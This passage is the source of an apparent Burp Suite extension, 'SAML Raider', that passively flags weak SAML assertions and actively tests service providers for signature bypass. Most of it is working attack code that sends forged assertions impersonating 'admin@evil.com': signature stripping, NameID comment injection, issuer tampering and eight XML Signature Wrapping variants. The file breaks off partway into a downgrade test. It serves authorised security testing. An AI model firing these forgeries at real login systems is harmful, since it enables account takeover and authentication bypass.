// SAML Raider — SAML assertion detection, decoding, and active signature testing
// Passive: Detects SAMLResponse/SAMLRequest, checks for weak signatures, missing time constraints.
// Active: Signature stripping, comment injection, XSW attacks (8 variants), NameID tampering,
//         signature algorithm downgrade, time condition bypass, RelayState manipulation.

registerExtenderCallbacks({
    extensionName: "SAML Raider",
    extensionDescription: "Detects SAML assertions, decodes them, and actively tests for signature bypass, XML signature wrapping (8 XSW variants), and SAML manipulation attacks",
    extensionVersion: "3.0.0",
    extensionAuthor: "Pry"
});

function getHeader(headers, name) {
    if (!headers) return null;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) {
            return headers[keys[i]];
        }
    }
    return null;
}

function extractParam(data, paramName) {
    if (!data) return null;
    var parts = data.split("&");
    for (var i = 0; i < parts.length; i++) {
        var eqIdx = parts[i].indexOf("=");
        if (eqIdx !== -1) {
            var key = parts[i].substring(0, eqIdx);
            if (key === paramName) {
                var value = parts[i].substring(eqIdx + 1);
                try {
                    return helpers.urlDecode(value);
                } catch (e) {
                    return value;
                }
            }
        }
    }
    return null;
}

function replaceParam(data, paramName, newValue) {
    if (!data) return data;
    var parts = data.split("&");
    var result = [];
    for (var i = 0; i < parts.length; i++) {
        var eqIdx = parts[i].indexOf("=");
        if (eqIdx !== -1) {
            var key = parts[i].substring(0, eqIdx);
            if (key === paramName) {
                result.push(key + "=" + helpers.urlEncode(newValue));
            } else {
                result.push(parts[i]);
            }
        } else {
            result.push(parts[i]);
        }
    }
    return result.join("&");
}

function tryBase64Decode(str) {
    if (!str) return null;
    try {
        return helpers.base64Decode(str);
    } catch (e) {
        return null;
    }
}

function analyzeSAML(decoded, paramName, url) {
    var issues = [];

    if (!decoded || decoded.length < 10) return issues;

    var isSAML = decoded.indexOf("saml") !== -1 ||
        decoded.indexOf("SAML") !== -1 ||
        decoded.indexOf("Assertion") !== -1 ||
        decoded.indexOf("urn:oasis:names:tc:SAML") !== -1;

    if (!isSAML) return issues;

    var hasSignature = decoded.indexOf("SignatureValue") !== -1 ||
        decoded.indexOf("ds:Signature") !== -1 ||
        decoded.indexOf("DigestValue") !== -1;

    if (!hasSignature) {
        issues.push({
            name: "SAML Assertion Without Signature",
            detail: "SAML " + paramName + " at " + url + " does not contain a digital signature. " +
                "Unsigned SAML assertions can be forged by attackers to impersonate any user.",
            severity: "high",
            confidence: "firm",
            remediation: "Ensure all SAML assertions are digitally signed and that the service provider validates signatures.",
            url: url
        });
    }

    var assertionCount = 0;
    var searchStr = decoded;
    var idx = searchStr.indexOf("<saml:Assertion");
    while (idx !== -1) {
        assertionCount++;
        searchStr = searchStr.substring(idx + 16);
        idx = searchStr.indexOf("<saml:Assertion");
    }
    searchStr = decoded;
    idx = searchStr.indexOf("<Assertion");
    while (idx !== -1) {
        assertionCount++;
        searchStr = searchStr.substring(idx + 10);
        idx = searchStr.indexOf("<Assertion");
    }

    if (assertionCount > 1) {
        issues.push({
            name: "Potential SAML XML Signature Wrapping",
            detail: "Multiple SAML Assertion elements (" + assertionCount + ") detected in " + paramName + " at " + url + ". " +
                "This may indicate an XML Signature Wrapping (XSW) attack where a forged assertion is injected alongside the signed one.",
            severity: "medium",
            confidence: "tentative",
            remediation: "Implement strict XML schema validation and ensure only one Assertion element is processed.",
            url: url
        });
    }

    var weakSigAlgs = [
        { pattern: "rsa-sha1", name: "RSA-SHA1" },
        { pattern: "dsa-sha1", name: "DSA-SHA1" },
        { pattern: "sha1", name: "SHA1" }
    ];
    for (var s = 0; s < weakSigAlgs.length; s++) {
        if (decoded.toLowerCase().indexOf(weakSigAlgs[s].pattern) !== -1) {
            issues.push({
                name: "SAML Weak Signature Algorithm: " + weakSigAlgs[s].name,
                detail: "SAML assertion uses weak signature algorithm " + weakSigAlgs[s].name + " in " + paramName + " at " + url + ". " +
                    "SHA-1 based algorithms are considered cryptographically weak.",
                severity: "medium",
                confidence: "firm",
                remediation: "Use SHA-256 or stronger signature algorithms for SAML assertions.",
                url: url
            });
            break;
        }
    }

    var hasConditions = decoded.indexOf("Conditions") !== -1;
    var hasNotBefore = decoded.indexOf("NotBefore") !== -1;
    var hasNotOnOrAfter = decoded.indexOf("NotOnOrAfter") !== -1;

    if (hasConditions && (!hasNotBefore || !hasNotOnOrAfter)) {
        issues.push({
            name: "SAML Assertion Missing Time Constraints",
            detail: "SAML assertion in " + paramName + " at " + url + " has Conditions element but is missing " +
                (!hasNotBefore ? "NotBefore" : "") + (!hasNotOnOrAfter ? " NotOnOrAfter" : "") +
                " attribute(s). This may allow replay attacks.",
            severity: "medium",
            confidence: "tentative",
            remediation: "Include both NotBefore and NotOnOrAfter in SAML Conditions to prevent replay attacks.",
            url: url
        });
    }

    var issuerMatch = /<(?:saml:)?Issuer[^>]*>([^<]+)<\//.exec(decoded);
    var nameIDMatch = /<(?:saml:)?NameID[^>]*>([^<]+)<\//.exec(decoded);
    var destMatch = /Destination="([^"]+)"/.exec(decoded);

    if (issues.length === 0 || issuerMatch || nameIDMatch) {
        var detail = "SAML " + paramName + " detected at " + url + ".";
        if (issuerMatch) detail += " Issuer: " + issuerMatch[1] + ".";
        if (nameIDMatch) detail += " NameID: " + nameIDMatch[1] + ".";
        if (destMatch) detail += " Destination: " + destMatch[1] + ".";
        if (hasSignature) detail += " Signature present.";

        issues.push({
            name: "SAML Assertion Detected",
            detail: detail,
            severity: "info",
            confidence: "certain",
            remediation: "Review SAML implementation for adherence to SAML 2.0 security best practices.",
            url: url
        });
    }

    return issues;
}

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!req || !req.url) return [];

        var url = req.url;
        var issues = [];

        var qIdx = url.indexOf("?");
        var queryStr = qIdx !== -1 ? url.substring(qIdx + 1) : "";
        var body = req.body || "";

        var sources = [queryStr, body];
        var samlParams = ["SAMLResponse", "SAMLRequest"];

        for (var s = 0; s < sources.length; s++) {
            for (var p = 0; p < samlParams.length; p++) {
                var value = extractParam(sources[s], samlParams[p]);
                if (value) {
                    var decoded = tryBase64Decode(value);
                    if (decoded) {
                        var samlIssues = analyzeSAML(decoded, samlParams[p], url);
                        for (var si = 0; si < samlIssues.length; si++) {
                            issues.push(samlIssues[si]);
                        }
                    }
                }
            }
        }

        if (resp && resp.body) {
            var respBody = resp.body;
            if (respBody.indexOf("SAMLResponse") !== -1 || respBody.indexOf("SAMLRequest") !== -1) {
                var samlValuePattern = /(?:SAMLResponse|SAMLRequest)[^a-zA-Z0-9]*(?:value="|>)([a-zA-Z0-9+\/=]+)/g;
                samlValuePattern.lastIndex = 0;
                var match;
                while ((match = samlValuePattern.exec(respBody)) !== null) {
                    var decoded2 = tryBase64Decode(match[1]);
                    if (decoded2) {
                        var respIssues = analyzeSAML(decoded2, "SAMLResponse (in response body)", url);
                        for (var ri = 0; ri < respIssues.length; ri++) {
                            issues.push(respIssues[ri]);
                        }
                    }
                }
            }
        }

        if (issues.length > 0) {
            callbacks.printOutput("[SAML Raider] Found " + issues.length + " SAML finding(s) at " + url);
        }
        return issues;
    }
});

// ========== HELPER: Extract SAML from request ==========

function extractSAMLFromRequest(targetURL, requestData) {
    var body = (requestData && requestData.body) ? requestData.body : "";
    var qIdx = targetURL.indexOf("?");
    var queryStr = qIdx !== -1 ? targetURL.substring(qIdx + 1) : "";

    var sources = [body, queryStr];
    var samlParams = ["SAMLResponse", "SAMLRequest"];

    for (var s = 0; s < sources.length; s++) {
        for (var p = 0; p < samlParams.length; p++) {
            var value = extractParam(sources[s], samlParams[p]);
            if (value) {
                return { paramName: samlParams[p], encoded: value, source: s === 0 ? "body" : "query" };
            }
        }
    }
    return null;
}

// Helper: send a modified SAML assertion and return the response
function sendModifiedSAML(method, targetURL, headers, body, samlData, modifiedXML) {
    var encoded = helpers.base64Encode(modifiedXML);
    var newBody = body.replace(samlData.encoded, helpers.urlEncode(encoded));
    if (newBody === body) {
        newBody = body.replace(helpers.urlEncode(samlData.encoded), helpers.urlEncode(encoded));
    }
    return helpers.makeHttpRequest(method, targetURL, headers, newBody);
}

// Helper: extract the full assertion element from decoded SAML XML
function extractAssertion(decoded) {
    // Try saml:Assertion first, then Assertion
    var patterns = [
        { open: "<saml:Assertion", close: "</saml:Assertion>" },
        { open: "<Assertion", close: "</Assertion>" }
    ];
    for (var i = 0; i < patterns.length; i++) {
        var startIdx = decoded.indexOf(patterns[i].open);
        if (startIdx === -1) continue;
        var endIdx = decoded.indexOf(patterns[i].close, startIdx);
        if (endIdx === -1) continue;
        return {
            full: decoded.substring(startIdx, endIdx + patterns[i].close.length),
            startIdx: startIdx,
            endIdx: endIdx + patterns[i].close.length,
            prefix: patterns[i].open.indexOf("saml:") !== -1 ? "saml:" : ""
        };
    }
    return null;
}

// Helper: extract ds:Signature from decoded SAML XML
function extractSignature(decoded) {
    var patterns = [
        { open: "<ds:Signature", close: "</ds:Signature>" },
        { open: "<Signature", close: "</Signature>" }
    ];
    for (var i = 0; i < patterns.length; i++) {
        var startIdx = decoded.indexOf(patterns[i].open);
        if (startIdx === -1) continue;
        var endIdx = decoded.indexOf(patterns[i].close, startIdx);
        if (endIdx === -1) continue;
        return {
            full: decoded.substring(startIdx, endIdx + patterns[i].close.length),
            startIdx: startIdx,
            endIdx: endIdx + patterns[i].close.length
        };
    }
    return null;
}

// Helper: remove signature from an assertion string
function stripSignature(assertionXML) {
    var result = assertionXML.replace(/<ds:Signature[\s\S]*?<\/ds:Signature>/gi, "");
    result = result.replace(/<Signature[\s\S]*?<\/Signature>/gi, "");
    return result;
}

// Helper: replace NameID value in XML
function replaceNameID(xml, newValue) {
    return xml.replace(/(<(?:saml:)?NameID[^>]*>)[^<]*(<\/)/, "$1" + newValue + "$2");
}

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

// --- Test SAML Signature Bypass ---

callbacks.addContextMenuItem("Test SAML Signature Bypass", "test-signature");
callbacks.registerContextMenuHandler("test-signature", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === Testing SAML Signature Bypass on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "POST";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found in request.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not base64-decode the SAML assertion.");
        return null;
    }

    callbacks.printOutput("[SAML Raider] Found " + samlData.paramName + " in " + samlData.source + " (" + decoded.length + " bytes)");
    var findings = 0;

    // Test 1: Signature stripping
    var stripped = decoded.replace(/<ds:Signature[\s\S]*?<\/ds:Signature>/gi, "");
    stripped = stripped.replace(/<Signature[\s\S]*?<\/Signature>/gi, "");

    if (stripped !== decoded) {
        callbacks.printOutput("[SAML Raider] Testing: Signature stripping (removing ds:Signature blocks)...");
        var resp = sendModifiedSAML(method, targetURL, headers, body, samlData, stripped);
        if (resp && resp.status) {
            callbacks.printOutput("[SAML Raider] Signature-stripped response: HTTP " + resp.status);
            if (resp.status >= 200 && resp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML assertion with signature REMOVED!");
                helpers.reportFinding(
                    "SAML Signature Bypass: Signature Stripping",
                    "critical",
                    "The service provider at " + targetURL + " accepted a SAML assertion after the " +
                    "ds:Signature element was completely removed (HTTP " + resp.status + "). " +
                    "An attacker can forge arbitrary SAML assertions to impersonate any user.",
                    targetURL
                );
                findings++;
            }
        }
    }

    // Test 2: Comment injection in NameID
    var nameIDMatch = /<(?:saml:)?NameID([^>]*)>([^<]+)<\//.exec(decoded);
    if (nameIDMatch) {
        var originalNameID = nameIDMatch[2];
        callbacks.printOutput("[SAML Raider] Testing: Comment injection in NameID (original: " + originalNameID + ")...");

        var mid = Math.floor(originalNameID.length / 2);
        var injectedNameID = originalNameID.substring(0, mid) + "<!--injected-->" + originalNameID.substring(mid);
        var commentInjected = decoded.replace(originalNameID, injectedNameID);

        var commentResp = sendModifiedSAML(method, targetURL, headers, body, samlData, commentInjected);
        if (commentResp && commentResp.status) {
            callbacks.printOutput("[SAML Raider] Comment-injected response: HTTP " + commentResp.status);
            if (commentResp.status >= 200 && commentResp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML with XML comment injection in NameID!");
                helpers.reportFinding(
                    "SAML Comment Injection in NameID",
                    "high",
                    "The service provider at " + targetURL + " accepted a SAML assertion with an XML comment " +
                    "injected into the NameID ('" + injectedNameID + "'). This can be used to bypass signature " +
                    "validation while altering the authenticated identity.",
                    targetURL
                );
                findings++;
            }
        }
    }

    // Test 3: Modify assertion attributes without touching signature
    var issuerMatch2 = /<(?:saml:)?Issuer[^>]*>([^<]+)<\//.exec(decoded);
    if (issuerMatch2) {
        callbacks.printOutput("[SAML Raider] Testing: Issuer modification (original: " + issuerMatch2[1] + ")...");
        var modifiedDecoded = decoded.replace(issuerMatch2[1], "https://evil-idp.example.com");
        var modResp = sendModifiedSAML(method, targetURL, headers, body, samlData, modifiedDecoded);
        if (modResp && modResp.status) {
            callbacks.printOutput("[SAML Raider] Modified-issuer response: HTTP " + modResp.status);
            if (modResp.status >= 200 && modResp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML with modified Issuer (no signature check)!");
                helpers.reportFinding(
                    "SAML Signature Bypass: Modified Assertion Accepted",
                    "critical",
                    "The service provider at " + targetURL + " accepted a SAML assertion with a modified Issuer " +
                    "field (HTTP " + modResp.status + "). Signature validation is not properly enforced.",
                    targetURL
                );
                findings++;
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[SAML Raider] Result: No signature bypass detected. Server appears to validate signatures.");
    } else {
        callbacks.printOutput("[SAML Raider] Result: " + findings + " signature bypass(es) found.");
    }
    callbacks.printOutput("[SAML Raider] === Signature bypass test complete ===\n");
    return null;
});

// --- Decode SAML Assertion ---

callbacks.addContextMenuItem("Decode SAML Assertion", "decode-saml");
callbacks.registerContextMenuHandler("decode-saml", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === Decoding SAML Assertion from " + targetURL + " ===");

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found in request.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not base64-decode the SAML data.");
        return null;
    }

    callbacks.printOutput("[SAML Raider] Parameter: " + samlData.paramName + " (" + samlData.source + ")");
    callbacks.printOutput("[SAML Raider] Decoded size: " + decoded.length + " bytes");
    callbacks.printOutput("[SAML Raider] --- BEGIN DECODED SAML ---");

    var formatted = decoded.replace(/></g, ">\n<");
    if (formatted.length > 5000) {
        callbacks.printOutput(formatted.substring(0, 5000));
        callbacks.printOutput("[SAML Raider] ... (truncated, " + formatted.length + " total chars)");
    } else {
        callbacks.printOutput(formatted);
    }
    callbacks.printOutput("[SAML Raider] --- END DECODED SAML ---");

    var issuerMatch3 = /<(?:saml:)?Issuer[^>]*>([^<]+)<\//.exec(decoded);
    var nameIDMatch2 = /<(?:saml:)?NameID[^>]*>([^<]+)<\//.exec(decoded);
    var destMatch = /Destination="([^"]+)"/.exec(decoded);
    var audienceMatch = /<(?:saml:)?Audience[^>]*>([^<]+)<\//.exec(decoded);
    var hasSignature = decoded.indexOf("ds:Signature") !== -1 || decoded.indexOf("SignatureValue") !== -1;

    callbacks.printOutput("\n[SAML Raider] Summary:");
    if (issuerMatch3) callbacks.printOutput("  Issuer: " + issuerMatch3[1]);
    if (nameIDMatch2) callbacks.printOutput("  NameID: " + nameIDMatch2[1]);
    if (destMatch) callbacks.printOutput("  Destination: " + destMatch[1]);
    if (audienceMatch) callbacks.printOutput("  Audience: " + audienceMatch[1]);
    callbacks.printOutput("  Signature: " + (hasSignature ? "present" : "MISSING"));
    callbacks.printOutput("[SAML Raider] === Decode complete ===\n");
    return null;
});

// --- XSW Attack Suite (all 8 variants) ---

callbacks.addContextMenuItem("XSW Attack Suite", "xsw-suite");
callbacks.registerContextMenuHandler("xsw-suite", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === XSW Attack Suite (8 variants) on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "POST";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found in request.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not decode SAML assertion.");
        return null;
    }

    var hasSignature = decoded.indexOf("ds:Signature") !== -1 || decoded.indexOf("<Signature") !== -1;
    if (!hasSignature) {
        callbacks.printOutput("[SAML Raider] Result: No signature in assertion -- XSW not applicable (try signature stripping instead).");
        return null;
    }

    var assertion = extractAssertion(decoded);
    if (!assertion) {
        callbacks.printOutput("[SAML Raider] Result: Could not extract Assertion element from SAML XML.");
        return null;
    }

    var sig = extractSignature(decoded);
    var evilNameID = "admin@evil.com";
    var findings = 0;

    // Build a forged assertion: copy the original, strip signature, change NameID
    var forgedAssertion = stripSignature(assertion.full);
    forgedAssertion = replaceNameID(forgedAssertion, evilNameID);

    // --- XSW1: Move the original assertion, insert a modified copy before the signature ---
    // The modified unsigned assertion is placed before the Signature element in the Response,
    // and the original signed assertion is moved after it (or kept in place).
    callbacks.printOutput("[SAML Raider] Testing XSW1: Modified assertion before the signature...");
    var xsw1 = decoded.substring(0, assertion.startIdx) + forgedAssertion + decoded.substring(assertion.startIdx);
    var xsw1Resp = sendModifiedSAML(method, targetURL, headers, body, samlData, xsw1);
    if (xsw1Resp && xsw1Resp.status) {
        callbacks.printOutput("[SAML Raider] XSW1 response: HTTP " + xsw1Resp.status);
        if (xsw1Resp.status >= 200 && xsw1Resp.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: XSW1 succeeded -- forged assertion before signature accepted!");
            helpers.reportFinding(
                "SAML XML Signature Wrapping (XSW1)",
                "critical",
                "XSW1 attack succeeded at " + targetURL + ". A modified unsigned assertion (NameID: " + evilNameID +
                ") was inserted before the signature, and the original signed assertion was kept. " +
                "The server processed the forged assertion (HTTP " + xsw1Resp.status + ").",
                targetURL
            );
            findings++;
        }
    }

    // --- XSW2: Detach the signature from the assertion, add modified assertion ---
    // Move the Signature out of the Assertion into the Response level, then replace the
    // assertion content with the forged one.
    callbacks.printOutput("[SAML Raider] Testing XSW2: Detached signature + modified assertion...");
    if (sig) {
        var assertionNoSig = stripSignature(assertion.full);
        var forgedAssertion2 = replaceNameID(assertionNoSig, evilNameID);
        // Place the forged assertion where the original was, and append the signature after it
        var xsw2 = decoded.substring(0, assertion.startIdx) + forgedAssertion2 + sig.full + decoded.substring(assertion.endIdx);
        var xsw2Resp = sendModifiedSAML(method, targetURL, headers, body, samlData, xsw2);
        if (xsw2Resp && xsw2Resp.status) {
            callbacks.printOutput("[SAML Raider] XSW2 response: HTTP " + xsw2Resp.status);
            if (xsw2Resp.status >= 200 && xsw2Resp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: XSW2 succeeded -- detached signature accepted!");
                helpers.reportFinding(
                    "SAML XML Signature Wrapping (XSW2)",
                    "critical",
                    "XSW2 attack succeeded at " + targetURL + ". The signature was detached from the assertion " +
                    "and a modified assertion (NameID: " + evilNameID + ") was accepted (HTTP " + xsw2Resp.status + ").",
                    targetURL
                );
                findings++;
            }
        }
    }

    // --- XSW3: Insert modified assertion as sibling BEFORE the original ---
    callbacks.printOutput("[SAML Raider] Testing XSW3: Modified assertion as sibling before original...");
    var xsw3 = decoded.substring(0, assertion.startIdx) + forgedAssertion + decoded.substring(assertion.startIdx);
    // Differentiate from XSW1 by adding an ID attribute to the forged assertion
    xsw3 = xsw3.replace(forgedAssertion, forgedAssertion.replace(/<(?:saml:)?Assertion/, "<" + assertion.prefix + "Assertion ID=\"_forged_xsw3\""));
    var xsw3Resp = sendModifiedSAML(method, targetURL, headers, body, samlData, xsw3);
    if (xsw3Resp && xsw3Resp.status) {
        callbacks.printOutput("[SAML Raider] XSW3 response: HTTP " + xsw3Resp.status);
        if (xsw3Resp.status >= 200 && xsw3Resp.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: XSW3 succeeded -- sibling assertion before original accepted!");
            helpers.reportFinding(
                "SAML XML Signature Wrapping (XSW3)",
                "critical",
                "XSW3 attack succeeded at " + targetURL + ". A modified assertion (NameID: " + evilNameID +
                ") was inserted as a sibling before the original signed assertion (HTTP " + xsw3Resp.status + ").",
                targetURL
            );
            findings++;
        }
    }

    // --- XSW4: Insert modified assertion as sibling AFTER the original ---
    callbacks.printOutput("[SAML Raider] Testing XSW4: Modified assertion as sibling after original...");
    var xsw4 = decoded.substring(0, assertion.endIdx) + forgedAssertion + decoded.substring(assertion.endIdx);
    var xsw4Resp = sendModifiedSAML(method, targetURL, headers, body, samlData, xsw4);
    if (xsw4Resp && xsw4Resp.status) {
        callbacks.printOutput("[SAML Raider] XSW4 response: HTTP " + xsw4Resp.status);
        if (xsw4Resp.status >= 200 && xsw4Resp.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: XSW4 succeeded -- sibling assertion after original accepted!");
            helpers.reportFinding(
                "SAML XML Signature Wrapping (XSW4)",
                "critical",
                "XSW4 attack succeeded at " + targetURL + ". A modified assertion (NameID: " + evilNameID +
                ") was inserted as a sibling after the original signed assertion (HTTP " + xsw4Resp.status + ").",
                targetURL
            );
            findings++;
        }
    }

    // --- XSW5: Move signed assertion into Extensions, add modified at original position ---
    callbacks.printOutput("[SAML Raider] Testing XSW5: Signed assertion into Extensions, modified at original position...");
    var extensionsWrapper = "<" + assertion.prefix + "Extensions>" + assertion.full + "</" + assertion.prefix + "Extensions>";
    var xsw5 = decoded.substring(0, assertion.startIdx) + forgedAssertion + extensionsWrapper + decoded.substring(assertion.endIdx);
    var xsw5Resp = sendModifiedSAML(method, targetURL, headers, body, samlData, xsw5);
    if (xsw5Resp && xsw5Resp.status) {
        callbacks.printOutput("[SAML Raider] XSW5 response: HTTP " + xsw5Resp.status);
        if (xsw5Resp.status >= 200 && xsw5Resp.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: XSW5 succeeded -- signed assertion moved to Extensions!");
            helpers.reportFinding(
                "SAML XML Signature Wrapping (XSW5)",
                "critical",
                "XSW5 attack succeeded at " + targetURL + ". The original signed assertion was moved into an " +
                "Extensions element and a modified assertion (NameID: " + evilNameID + ") was placed at the " +
                "original position (HTTP " + xsw5Resp.status + ").",
                targetURL
            );
            findings++;
        }
    }

    // --- XSW6: Clone assertion, modify clone, insert before signature ---
    callbacks.printOutput("[SAML Raider] Testing XSW6: Cloned modified assertion before signature...");
    if (sig) {
        var xsw6 = decoded.substring(0, sig.startIdx) + forgedAssertion + decoded.substring(sig.startIdx);
        var xsw6Resp = sendModifiedSAML(method, targetURL, headers, body, samlData, xsw6);
        if (xsw6Resp && xsw6Resp.status) {
            callbacks.printOutput("[SAML Raider] XSW6 response: HTTP " + xsw6Resp.status);
            if (xsw6Resp.status >= 200 && xsw6Resp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: XSW6 succeeded -- cloned modified assertion before signature!");
                helpers.reportFinding(
                    "SAML XML Signature Wrapping (XSW6)",
                    "critical",
                    "XSW6 attack succeeded at " + targetURL + ". A cloned modified assertion (NameID: " + evilNameID +
                    ") was inserted before the ds:Signature element (HTTP " + xsw6Resp.status + ").",
                    targetURL
                );
                findings++;
            }
        }
    }

    // --- XSW7: Add second Extensions element with modified assertion ---
    callbacks.printOutput("[SAML Raider] Testing XSW7: Second Extensions element with modified assertion...");
    var secondExtensions = "<" + assertion.prefix + "Extensions><" + assertion.prefix + "Assertion>" +
        "<" + assertion.prefix + "NameID>admin@evil.com</" + assertion.prefix + "NameID>" +
        "</" + assertion.prefix + "Assertion></" + assertion.prefix + "Extensions>";
    // Insert the second Extensions just before the closing tag of the Response
    var responseClosePatterns = ["</samlp:Response>", "</Response>", "</saml2p:Response>"];
    var xsw7 = decoded;
    for (var rc = 0; rc < responseClosePatterns.length; rc++) {
        var rcIdx = decoded.indexOf(responseClosePatterns[rc]);
        if (rcIdx !== -1) {
            xsw7 = decoded.substring(0, rcIdx) + secondExtensions + decoded.substring(rcIdx);
            break;
        }
    }
    var xsw7Resp = sendModifiedSAML(method, targetURL, headers, body, samlData, xsw7);
    if (xsw7Resp && xsw7Resp.status) {
        callbacks.printOutput("[SAML Raider] XSW7 response: HTTP " + xsw7Resp.status);
        if (xsw7Resp.status >= 200 && xsw7Resp.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: XSW7 succeeded -- second Extensions with modified assertion!");
            helpers.reportFinding(
                "SAML XML Signature Wrapping (XSW7)",
                "critical",
                "XSW7 attack succeeded at " + targetURL + ". A second Extensions element containing a modified " +
                "assertion (NameID: " + evilNameID + ") was appended to the Response (HTTP " + xsw7Resp.status + ").",
                targetURL
            );
            findings++;
        }
    }

    // --- XSW8: Wrap original assertion in Object element, add modified assertion ---
    callbacks.printOutput("[SAML Raider] Testing XSW8: Original in Object wrapper, modified assertion added...");
    var objectWrapped = "<Object>" + assertion.full + "</Object>";
    var xsw8 = decoded.substring(0, assertion.startIdx) + forgedAssertion + objectWrapped + decoded.substring(assertion.endIdx);
    var xsw8Resp = sendModifiedSAML(method, targetURL, headers, body, samlData, xsw8);
    if (xsw8Resp && xsw8Resp.status) {
        callbacks.printOutput("[SAML Raider] XSW8 response: HTTP " + xsw8Resp.status);
        if (xsw8Resp.status >= 200 && xsw8Resp.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: XSW8 succeeded -- original in Object, forged assertion accepted!");
            helpers.reportFinding(
                "SAML XML Signature Wrapping (XSW8)",
                "critical",
                "XSW8 attack succeeded at " + targetURL + ". The original signed assertion was wrapped in an " +
                "Object element and a modified assertion (NameID: " + evilNameID + ") was placed at the original " +
                "position (HTTP " + xsw8Resp.status + ").",
                targetURL
            );
            findings++;
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[SAML Raider] Result: No XSW vulnerabilities detected across all 8 variants.");
    } else {
        callbacks.printOutput("[SAML Raider] Result: " + findings + " of 8 XSW attack(s) succeeded.");
    }
    callbacks.printOutput("[SAML Raider] === XSW Attack Suite complete ===\n");
    return null;
});

// --- Comment Injection ---

callbacks.addContextMenuItem("SAML Comment Injection", "saml-comment-inject");
callbacks.registerContextMenuHandler("saml-comment-inject", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === Comment Injection Test on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "POST";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not decode SAML.");
        return null;
    }

    var nameIDMatch = /<(?:saml:)?NameID([^>]*)>([^<]+)<\//.exec(decoded);
    if (!nameIDMatch) {
        callbacks.printOutput("[SAML Raider] Result: No NameID element found.");
        return null;
    }

    var originalNameID = nameIDMatch[2];
    var findings = 0;

    // Technique 1: Comment that truncates the value
    // e.g., "user@example.com" -> "admin<!--" + original_suffix + "-->@evil.com"
    var commentPayloads = [
        { desc: "Mid-value comment", value: originalNameID.substring(0, 3) + "<!--" + originalNameID.substring(3) + "-->" + "admin@evil.com" },
        { desc: "Prepend via comment", value: "admin@evil.com<!--" + originalNameID + "-->" },
        { desc: "Append via comment", value: "<!--" + originalNameID + "-->admin@evil.com" },
        { desc: "Empty comment split", value: originalNameID.substring(0, Math.floor(originalNameID.length / 2)) + "<!---->" + originalNameID.substring(Math.floor(originalNameID.length / 2)) }
    ];

    for (var i = 0; i < commentPayloads.length; i++) {
        var cp = commentPayloads[i];
        callbacks.printOutput("[SAML Raider] Testing: " + cp.desc + " -> " + cp.value.substring(0, 60) + "...");
        var modified = decoded.replace(originalNameID, cp.value);
        var resp = sendModifiedSAML(method, targetURL, headers, body, samlData, modified);
        if (resp && resp.status && resp.status >= 200 && resp.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: Comment injection '" + cp.desc + "' accepted (HTTP " + resp.status + ")!");
            helpers.reportFinding(
                "SAML Comment Injection: " + cp.desc,
                "high",
                "Comment injection in NameID accepted at " + targetURL + ". Technique: " + cp.desc +
                ". Modified NameID: " + cp.value.substring(0, 100) + " (HTTP " + resp.status + "). " +
                "This can alter the authenticated identity without breaking the XML signature.",
                targetURL
            );
            findings++;
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[SAML Raider] Result: No comment injection accepted.");
    } else {
        callbacks.printOutput("[SAML Raider] Result: " + findings + " comment injection(s) succeeded.");
    }
    callbacks.printOutput("[SAML Raider] === Comment Injection test complete ===\n");
    return null;
});

// --- Signature Algorithm Downgrade ---

callbacks.addContextMenuItem("SAML Signature Algorithm Downgrade", "saml-sig-downgrade");
callbacks.registerContextMenuHandler("saml-sig-downgrade", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === Signature Algorithm Downgrade Test on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "POST";
